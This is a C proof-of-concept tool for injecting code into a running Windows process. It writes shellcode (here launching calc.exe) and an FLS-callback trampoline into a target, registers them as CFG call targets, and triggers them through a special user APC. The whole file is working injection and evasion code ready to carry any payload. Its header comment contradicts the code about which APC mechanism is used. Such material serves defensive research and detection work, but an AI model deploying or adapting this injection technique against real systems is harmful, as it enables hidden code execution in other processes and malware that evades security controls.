// fls_inject.c - FLS Callback Trampoline Injection POC
// Compile: cl /nologo fls_inject.c /link kernel32.lib user32.lib advapi32.lib
// Usage:   fls_inject.exe <PID>
//
// Mechanism:
//   1. Open target process.
//   2. Allocate + write calc x64 shellcode (RX).
//   3. Write a trampoline (jmp shellcode) that acts as the FLS callback.
//   4. Queue an APC to an existing target thread. The APC stub:
//        - FlsAlloc(trampoline)      -> registers a callback slot
//        - FlsSetValue(slot, slot)   -> harmless data
//        - RtlExitUserThread(0)      -> forces the loader to walk FLS callbacks
//   5. On thread teardown the loader invokes our trampoline -> shellcode.
//
// No thread is created in the target; QueueUserAPC drives an existing thread.
// The target thread must reach an alertable wait for the APC to fire.

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <string.h>

#pragma comment(lib, "kernel32.lib")

// ---------------------------------------------------------------------------
// calc.exe x64 shellcode (WinExec("calc.exe", SW_SHOW))
// Standard Metasploit-style stub; position independent.
// ---------------------------------------------------------------------------
static unsigned char g_CalcShellcode[] =
{
	0x53, 0x56, 0x57, 0x55, 0x54, 0x58, 0x66, 0x83, 0xE4, 0xF0, 0x50, 0x6A,
	0x60, 0x5A, 0x68, 0x63, 0x61, 0x6C, 0x63, 0x54, 0x59, 0x48, 0x29, 0xD4,
	0x65, 0x48, 0x8B, 0x32, 0x48, 0x8B, 0x76, 0x18, 0x48, 0x8B, 0x76, 0x10,
	0x48, 0xAD, 0x48, 0x8B, 0x30, 0x48, 0x8B, 0x7E, 0x30, 0x03, 0x57, 0x3C,
	0x8B, 0x5C, 0x17, 0x28, 0x8B, 0x74, 0x1F, 0x20, 0x48, 0x01, 0xFE, 0x8B,
	0x54, 0x1F, 0x24, 0x0F, 0xB7, 0x2C, 0x17, 0x8D, 0x52, 0x02, 0xAD, 0x81,
	0x3C, 0x07, 0x57, 0x69, 0x6E, 0x45, 0x75, 0xEF, 0x8B, 0x74, 0x1F, 0x1C,
	0x48, 0x01, 0xFE, 0x8B, 0x34, 0xAE, 0x48, 0x01, 0xF7, 0x6A, 0x05, 0x5A, 0xFF, 0xD7,
	0x48, 0x83, 0xC4, 0x68, 0x5C, 0x5D, 0x5F, 0x5E, 0x5B, 0xC3
};

// ---------------------------------------------------------------------------
// Tiny byte-buffer emitter — eliminates offset arithmetic in stub building.
// ---------------------------------------------------------------------------
typedef struct {
    unsigned char b[512];
    size_t        n;
} buf_t;

static void emit(buf_t* b, const void* p, size_t len)
{
    if (b->n + len > sizeof(b->b)) return;
    memcpy(b->b + b->n, p, len);
    b->n += len;
}

static void emit_u8(buf_t* b, unsigned char v)   { emit(b, &v, 1); }
static void emit_u32(buf_t* b, unsigned int v)   { emit(b, &v, 4); }
static void emit_u64(buf_t* b, unsigned long long v) { emit(b, &v, 8); }

// Emit "mov rcx, imm64" / "mov rax, imm64" / "mov rdx, imm64" etc.
static void emit_mov_rcx_imm64(buf_t* b, unsigned long long v) { emit_u8(b,0x48); emit_u8(b,0xB9); emit_u64(b,v); }
static void emit_mov_rax_imm64(buf_t* b, unsigned long long v) { emit_u8(b,0x48); emit_u8(b,0xB8); emit_u64(b,v); }
static void emit_mov_rdx_imm64(buf_t* b, unsigned long long v) { emit_u8(b,0x48); emit_u8(b,0xBA); emit_u64(b,v); }
static void emit_mov_rcx_imm32(buf_t* b, unsigned int v)       { emit_u8(b,0x48); emit_u8(b,0xC7); emit_u8(b,0xC1); emit_u32(b,v); }
static void emit_call_rax(buf_t* b)                            { emit_u8(b,0xFF); emit_u8(b,0xD0); }

// ---------------------------------------------------------------------------
// Write the FLS callback trampoline into the target: "mov rax, <shellcode>; jmp rax"
// ---------------------------------------------------------------------------
static LPVOID BuildTrampoline(HANDLE hProc, LPVOID shellcode)
{
    buf_t b = {0};
    emit_mov_rax_imm64(&b, (unsigned long long)(ULONG_PTR)shellcode);
    emit_u8(&b, 0xFF); emit_u8(&b, 0xE0);   // jmp rax

    LPVOID mem = VirtualAllocEx(hProc, NULL, b.n,
                                MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!mem) return NULL;
    if (!WriteProcessMemory(hProc, mem, b.b, b.n, NULL)) {
        VirtualFreeEx(hProc, mem, 0, MEM_RELEASE);
        return NULL;
    }
    return mem;
}

// ---------------------------------------------------------------------------
// APC stub. Executed by a target thread when it reaches an alertable wait.
//
//   sub rsp, 0x28
//   mov rcx, <callback>        ; trampoline
//   mov rax, <flsAlloc>
//   call rax                   ; FlsAlloc(callback) -> slot
//   mov rcx, rax               ; slot
//   mov rdx, rcx               ; data = slot (arbitrary)
//   mov rax, <flsSetValue>
//   call rax                   ; FlsSetValue(slot, data)
//   mov rcx, <exitCode>
//   mov rax, <exitThread>
//   call rax                   ; RtlExitUserThread(exitCode) -> triggers FLS walk
//   add rsp, 0x28
//   ret
// ---------------------------------------------------------------------------
static LPVOID BuildApcStub(HANDLE hProc,
                           LPVOID flsAlloc, LPVOID flsSetValue,
                           LPVOID callback, LPVOID exitThread, DWORD exitCode)
{
    buf_t b = {0};

    emit_u8(&b,0x48); emit_u8(&b,0x83); emit_u8(&b,0xEC); emit_u8(&b,0x28); // sub rsp, 0x28

    emit_mov_rcx_imm64(&b, (unsigned long long)(ULONG_PTR)callback);          // rcx = trampoline
    emit_mov_rax_imm64(&b, (unsigned long long)(ULONG_PTR)flsAlloc);          // rax = FlsAlloc
    emit_call_rax(&b);                                                        // slot

    emit_u8(&b,0x48); emit_u8(&b,0x89); emit_u8(&b,0xC1);                    // mov rcx, rax
    emit_u8(&b,0x48); emit_u8(&b,0x89); emit_u8(&b,0xCA);                    // mov rdx, rcx

    emit_mov_rax_imm64(&b, (unsigned long long)(ULONG_PTR)flsSetValue);       // rax = FlsSetValue
    emit_call_rax(&b);                                                        // FlsSetValue(slot, data)

    emit_mov_rcx_imm32(&b, (unsigned int)exitCode);                           // rcx = exitCode
    emit_mov_rax_imm64(&b, (unsigned long long)(ULONG_PTR)exitThread);        // rax = RtlExitUserThread
    emit_call_rax(&b);                                                        // exit -> FLS walk

    emit_u8(&b,0x48); emit_u8(&b,0x83); emit_u8(&b,0xC4); emit_u8(&b,0x28); // add rsp, 0x28
    emit_u8(&b,0xC3);                                                         // ret

    LPVOID mem = VirtualAllocEx(hProc, NULL, b.n,
                                MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!mem) return NULL;
    if (!WriteProcessMemory(hProc, mem, b.b, b.n, NULL)) {
        VirtualFreeEx(hProc, mem, 0, MEM_RELEASE);
        return NULL;
    }
    return mem;
}

// ---------------------------------------------------------------------------
// Locate a thread ID in the target process.
// ---------------------------------------------------------------------------
static DWORD FindThreadInProcess(DWORD pid)
{
    DWORD tid = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;

    THREADENTRY32 te = {0};
    te.dwSize = sizeof(te);
    if (Thread32First(snap, &te)) {
        do {
            if (te.th32OwnerProcessID == pid) { tid = te.th32ThreadID; break; }
        } while (Thread32Next(snap, &te));
    }
    CloseHandle(snap);
    return tid;
}

// ---------------------------------------------------------------------------
// Resolve a remote function pointer by RVA-matching a local module against the
// target's module base. Assumes identical builds (POC-level assumption).
// ---------------------------------------------------------------------------
static HMODULE GetRemoteModule(HANDLE hProc, const char* name)
{
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32,
                                         GetProcessId(hProc));
    if (snap == INVALID_HANDLE_VALUE) return NULL;

    MODULEENTRY32 me = {0};
    me.dwSize = sizeof(me);
    HMODULE remote = NULL;
    if (Module32First(snap, &me)) {
        do {
            if (_stricmp(me.szModule, name) == 0) {
                remote = (HMODULE)me.modBaseAddr;
                break;
            }
        } while (Module32Next(snap, &me));
    }
    CloseHandle(snap);
    return remote;
}

static LPVOID ResolveRemoteProc(HANDLE hProc, const char* modName, const char* procName)
{
    HMODULE localMod = GetModuleHandleA(modName);
    if (!localMod) localMod = LoadLibraryA(modName);
    if (!localMod) return NULL;

    FARPROC localProc = GetProcAddress(localMod, procName);
    if (!localProc) return NULL;

    HMODULE remoteMod = GetRemoteModule(hProc, modName);
    if (!remoteMod) return NULL;

    ULONG_PTR offset = (ULONG_PTR)localProc - (ULONG_PTR)localMod;
    return (LPVOID)((ULONG_PTR)remoteMod + offset);
}

// ---------------------------------------------------------------------------
int main(int argc, char** argv)
{
    if (argc < 2) {
        printf("Usage: %s <PID>\n", argv[0]);
        return 1;
    }

    DWORD pid = (DWORD)atoi(argv[1]);
    printf("[*] Target PID: %lu\n", pid);

    HANDLE hProc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProc) {
        printf("[-] OpenProcess failed: %lu\n", GetLastError());
        return 1;
    }

    // 1. Write calc shellcode into the target.
    SIZE_T scSize = sizeof(g_CalcShellcode);
    LPVOID remoteSc = VirtualAllocEx(hProc, NULL, scSize,
                                    MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remoteSc) { printf("[-] VirtualAllocEx(sc) failed\n"); CloseHandle(hProc); return 1; }
    if (!WriteProcessMemory(hProc, remoteSc, g_CalcShellcode, scSize, NULL)) {
        printf("[-] WriteProcessMemory(sc) failed\n"); CloseHandle(hProc); return 1;
    }
    printf("[+] Shellcode @ %p\n", remoteSc);

    // 2. Build the FLS callback trampoline -> shellcode.
    LPVOID tramp = BuildTrampoline(hProc, remoteSc);
    if (!tramp) { printf("[-] trampoline build failed\n"); CloseHandle(hProc); return 1; }
    printf("[+] FLS trampoline @ %p\n", tramp);

    // 3. Resolve remote functions.
    LPVOID rFlsAlloc    = ResolveRemoteProc(hProc, "kernelbase.dll", "FlsAlloc");
    LPVOID rFlsSetValue = ResolveRemoteProc(hProc, "kernelbase.dll", "FlsSetValue");
    LPVOID rExitThread  = ResolveRemoteProc(hProc, "ntdll.dll",     "RtlExitUserThread");
    if (!rFlsAlloc || !rFlsSetValue || !rExitThread) {
        printf("[-] remote proc resolution failed (need matching build)\n");
        CloseHandle(hProc);
        return 1;
    }
    printf("[+] FlsAlloc=%p FlsSetValue=%p RtlExitUserThread=%p\n",
           rFlsAlloc, rFlsSetValue, rExitThread);

    // 4. Find a target thread.
    DWORD tid = FindThreadInProcess(pid);
    if (!tid) { printf("[-] no thread found in target\n"); CloseHandle(hProc); return 1; }
    HANDLE hThread = OpenThread(THREAD_ALL_ACCESS, FALSE, tid);
    if (!hThread) { printf("[-] OpenThread failed\n"); CloseHandle(hProc); return 1; }
    printf("[+] Using thread %lu\n", tid);

    // 5. Build the APC stub that registers the FLS callback and exits the thread.
    LPVOID stub = BuildApcStub(hProc, rFlsAlloc, rFlsSetValue,
                               tramp, rExitThread, 0);
    if (!stub) {
        printf("[-] APC stub build failed\n");
        CloseHandle(hThread); CloseHandle(hProc); return 1;
    }
    printf("[+] APC stub @ %p\n", stub);

    // 6. Mark trampoline + stub as valid CFG call targets (no-op if CFG off).
    typedef struct { ULONG_PTR Offset; ULONG_PTR Flags; } CFG_TARGET;
    typedef BOOL (WINAPI *pfnSetCfg)(HANDLE, PVOID, SIZE_T, ULONG, CFG_TARGET*);
    pfnSetCfg pSetCfg = (pfnSetCfg)GetProcAddress(
        GetModuleHandleA("kernelbase.dll"), "SetProcessValidCallTargets");
    if (pSetCfg) {
        CFG_TARGET ct = {0, 1}; // CFG_CALL_TARGET_VALID = 1
        pSetCfg(hProc, tramp, 4096, 1, &ct);
        ct.Offset = 0;
        pSetCfg(hProc, stub,  4096, 1, &ct);
        printf("[+] CFG call-target entries added\n");
    }

    // 7. Queue a special user APC (fires at next kernel->user transition,
    //    no alertable wait needed).  Requires Win10 RS5+ (build 17763).
    typedef NTSTATUS (NTAPI *pfnNtQueueApcThreadEx)(
        HANDLE, HANDLE, PVOID, PVOID, PVOID, PVOID);
    pfnNtQueueApcThreadEx pNtQueueApcThreadEx = (pfnNtQueueApcThreadEx)
        GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtQueueApcThreadEx");
    if (!pNtQueueApcThreadEx) {
        printf("[-] NtQueueApcThreadEx not found (need Win10 RS5+)\n");
        CloseHandle(hThread); CloseHandle(hProc); return 1;
    }
    NTSTATUS st = pNtQueueApcThreadEx(
        hThread, (HANDLE)1 /*QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC*/,
        stub, NULL, NULL, NULL);
    if (st != 0) {
        printf("[-] NtQueueApcThreadEx failed: 0x%08lX\n", (unsigned long)st);
        CloseHandle(hThread); CloseHandle(hProc); return 1;
    }
    printf("[+] Special user APC queued (no alertable wait needed)\n");

    Sleep(2000);

    CloseHandle(hThread);
    CloseHandle(hProc);
    printf("[+] Done.\n");
    return 0;
}
